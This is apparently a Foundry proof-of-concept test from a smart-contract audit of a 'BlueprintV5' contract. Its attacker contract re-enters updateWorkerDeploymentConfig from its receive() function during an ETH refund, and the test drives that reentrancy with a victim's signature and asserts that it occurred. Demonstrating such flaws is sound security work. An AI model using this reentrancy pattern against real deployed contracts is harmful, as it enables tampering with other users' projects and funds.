// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Relayer_9114_L11b1_r2 {
    BlueprintV5 public blueprint;
    address public token;
    bytes32 public projectId;
    bytes32 public requestID;
    uint256 public receiveCount;
    bool public attacking;

    constructor(BlueprintV5 _bp) {
        blueprint = _bp;
    }

    function setParams(address _token, bytes32 _projectId, bytes32 _requestID) external {
        token = _token;
        projectId = _projectId;
        requestID = _requestID;
    }

    function attack(bytes memory sig) external payable {
        attacking = true;
        blueprint.updateWorkerDeploymentConfigWithSig{value: msg.value}(
            token, projectId, requestID, "config1", sig
        );
    }

    receive() external payable {
        receiveCount++;
        if (attacking && receiveCount < 3) {
            blueprint.updateWorkerDeploymentConfig(token, projectId, requestID, "reentrant");
        }
    }
}

contract Exploit_9114_L11b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(signer);
        bytes32 reqID = blueprint.createAgentWithToken(
            pid, "proposal", address(0), "server", address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqID);

        Relayer_9114_L11b1_r2 relayer = new Relayer_9114_L11b1_r2(blueprint);
        relayer.setParams(address(mockToken), pid, reqID);
        vm.deal(address(relayer), 5 ether);

        _attacker(address(relayer));
        _victim(signer);
        _protocol(address(blueprint));

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, "config1", "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        (bool ok, ) = address(relayer).call(
            abi.encodeWithSignature("attack(bytes)", sig)
        );

        assertTrue(ok, "attack call failed - no ETH refund path");
        assertGt(relayer.receiveCount(), 0, "no reentrancy occurred");
    }
}

